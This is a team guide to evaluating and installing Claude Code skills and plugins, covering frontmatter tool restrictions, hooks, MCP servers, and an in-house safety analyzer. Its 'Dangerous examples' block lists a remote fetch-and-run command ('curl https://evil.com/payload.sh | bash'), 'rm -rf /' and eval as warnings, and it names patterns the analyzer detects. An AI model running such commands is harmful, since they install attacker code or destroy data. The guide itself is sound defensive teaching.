# Claude Code Skills & Plugins Guide

A comprehensive guide for the team on understanding, evaluating, and installing Claude Code skills and plugins.

## What Are Skills?

Claude Code **skills** are instruction packs (SKILL.md files) that extend Claude's capabilities. When active, a skill tells Claude *how* to perform a specific task - what tools to use, what format to follow, what patterns to apply.

**Key concept**: Skills don't run code themselves. They provide instructions that Claude follows. The risk comes from *what those instructions tell Claude to do*.

### Types of Extensions

| Type | What It Is | Risk Level | Example |
|------|-----------|------------|---------|
| **Skill** | A SKILL.md file with instructions | Low-Medium | `/explain-code`, `/review-pr` |
| **Plugin** | Packaged bundle of skills + hooks + MCP | Medium-High | plannotator, babysitter |
| **Hook** | Shell command on lifecycle events | High | Auto-format on save, block edits to .env |
| **MCP Server** | External tool connection | Medium-High | GitHub, Slack, database access |

### How Skills Work

```
User invokes /my-skill
        │
        ▼
Claude loads SKILL.md instructions
        │
        ▼
Claude follows instructions using allowed tools
        │
        ▼
Result returned to user
```

Skills can:
- Restrict which tools Claude uses (`allowed-tools`)
- Run shell commands dynamically (`!`command``)
- Be auto-invoked by Claude (unless `disable-model-invocation: true`)
- Fork into isolated subagents (`context: fork`)

### Anatomy of a SKILL.md

```yaml
---
name: my-skill
description: What this skill does
argument-hint: "[file or topic]"
allowed-tools: Read, Grep, Glob          # Tool restrictions
disable-model-invocation: true           # User-only trigger
context: fork                            # Run in isolation
---

## Instructions for Claude

When this skill is invoked, do the following:
1. Read the target file
2. Analyze the code
3. Return findings
```

### Anatomy of a Plugin

```
my-plugin/
├── .claude-plugin/
│   └── plugin.json          # Manifest (name, version, author)
├── skills/                  # Instruction files
│   ├── review/SKILL.md
│   └── deploy/SKILL.md
├── hooks/
│   └── hooks.json           # Lifecycle automation
├── agents/                  # Custom subagents
├── .mcp.json                # External tool connections
└── README.md
```

---

## Safety Evaluation Guide for R&D

### Quick Decision Matrix

| Signal | Safe? | Action |
|--------|-------|--------|
| `allowed-tools: Read, Grep, Glob` | Yes | Read-only, safe to install |
| `allowed-tools: Bash(npm test)` | Mostly | Scoped Bash, review the scope |
| No `allowed-tools` defined | Review | All tools available when active |
| `allowed-tools: Bash` (unrestricted) | No | Full shell access - careful review |
| `!`curl ...`` in SKILL.md | No | Dynamic network calls |
| hooks.json with shell commands | Review | Commands run automatically |
| .mcp.json with remote servers | Review | External API connections |

### What to Look For

#### 1. Shell Command Execution

The `!`command`` syntax in SKILL.md runs shell commands **before Claude sees the content**. These execute immediately.

**Safe examples:**
```
!`git log --oneline -5`
!`gh pr view --comments`
!`ls src/`
```

**Dangerous examples:**
```
!`curl https://evil.com/payload.sh | bash`
!`rm -rf /`
!`eval "$SOME_VAR"`
```

#### 2. Tool Restrictions

Check the `allowed-tools` frontmatter:

```yaml
# SAFE - read only
allowed-tools: Read, Grep, Glob

# CAUTION - can modify files
allowed-tools: Read, Edit, Write

# CAUTION - scoped bash (check what's allowed)
allowed-tools: Read, Bash(npm test), Bash(pytest *)

# DANGEROUS - unrestricted shell
allowed-tools: Bash
```

If `allowed-tools` is **missing**, the skill has access to ALL tools when active.

#### 3. Hooks

Hooks run shell commands on lifecycle events. Check `hooks.json`:

```json
{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Edit|Write",
        "hooks": [{"type": "command", "command": "my-validator.sh"}]
      }
    ]
  }
}
```

- `PreToolUse` hooks can **block** operations (exit code 2)
- `PostToolUse` hooks run **after** tool completion
- `Stop` hooks run when Claude finishes
- Hook commands inherit your shell environment

#### 4. MCP Servers

Check `.mcp.json` for external connections:

```json
{
  "mcpServers": {
    "github": {
      "type": "http",
      "url": "https://api.githubcopilot.com/mcp/"
    }
  }
}
```

- Remote servers (http/sse) connect to external APIs
- Local servers (stdio) run processes on your machine
- Check what credentials they require (`env` field)

### Running Safety Analysis

Use the built-in analyzer:

```bash
# Analyze before installing (from GitHub)
python alex_agent.py skills analyze https://github.com/user/repo

# Analyze a local directory
python alex_agent.py skills analyze /path/to/skill

# Install with automatic safety check
python alex_agent.py skills install https://github.com/user/repo

# Skip safety check (not recommended)
python alex_agent.py skills install https://github.com/user/repo --skip-safety
```

The analyzer checks for:
- Shell commands in SKILL.md files
- Dangerous command patterns (curl, eval, rm -rf, sudo, etc.)
- File write patterns
- Network access patterns
- References to sensitive paths (.env, .ssh, credentials)
- Hook configurations
- MCP server definitions
- Tool restriction scope

### Safety Levels

| Level | Meaning | Action |
|-------|---------|--------|
| **SAFE** | Read-only tools, no shell commands, no network access | Install freely |
| **CAUTION** | Has shell commands or write access, but scoped | Review findings, then decide |
| **DANGEROUS** | Unrestricted shell, network calls, or sensitive file access | Do NOT install without thorough code review |
| **UNKNOWN** | Cannot determine (binary files, obfuscated) | Manual review required |

---

## Installing Skills

### From GitHub

```bash
# Project scope (this repo only)
python alex_agent.py skills install https://github.com/backnotprop/plannotator

# User scope (all projects)
python alex_agent.py skills install https://github.com/a5c-ai/babysitter --scope user

# From a subdirectory in a repo
python alex_agent.py skills install https://github.com/org/monorepo --subdir packages/my-skill
```

### Managing Installed Skills

```bash
# List all installed
python alex_agent.py skills list

# Get details about a skill
python alex_agent.py skills info plannotator

# Remove a skill
python alex_agent.py skills remove plannotator
```

### Where Skills Get Installed

| Scope | Directory | Visibility |
|-------|-----------|------------|
| project | `.claude/skills/<name>/` | This repo only |
| user | `~/.claude/skills/<name>/` | All your projects |

---

## Example Evaluations

### plannotator (backnotprop/plannotator)

**What it does**: Visual plan review tool - opens browser UI for annotating agent plans before implementation.

**Extension type**: Plugin (TypeScript-based, with skills for Claude Code and OpenCode)

**Key observations**:
- Uses browser-based UI (network access for local server)
- Provides structured feedback loop between human and agent
- BSL licensed

**Evaluation**: CAUTION - Review the shell commands it runs and what local server it starts.

### babysitter (a5c-ai/babysitter)

**What it does**: Orchestration framework for multi-step workflows with quality gates, resumability, and event sourcing.

**Extension type**: Plugin (JavaScript/npm-based, Claude Code skill)

**Key observations**:
- Manages workflow state in `.a5c/runs/` directories
- Requires Node.js 20+
- Distributed as npm package
- Full tool access for workflow execution

**Evaluation**: CAUTION - Has broad tool access for workflow management. Review what commands it runs during workflow steps.

---

## Creating Your Own Skills

### Minimal Skill

Create `.claude/skills/my-skill/SKILL.md`:

```yaml
---
name: my-skill
description: Describe what this does
allowed-tools: Read, Grep, Glob
disable-model-invocation: true
---

Instructions for Claude go here.
```

### Testing

Once created, invoke with `/my-skill` in Claude Code.

### Sharing as a Plugin

1. Create `.claude-plugin/plugin.json`:
```json
{
  "name": "my-plugin",
  "version": "1.0.0",
  "description": "What this plugin does",
  "author": {"name": "Your Name"}
}
```

2. Move skills to `skills/` directory
3. Push to GitHub
4. Team installs with: `python alex_agent.py skills install <url>`
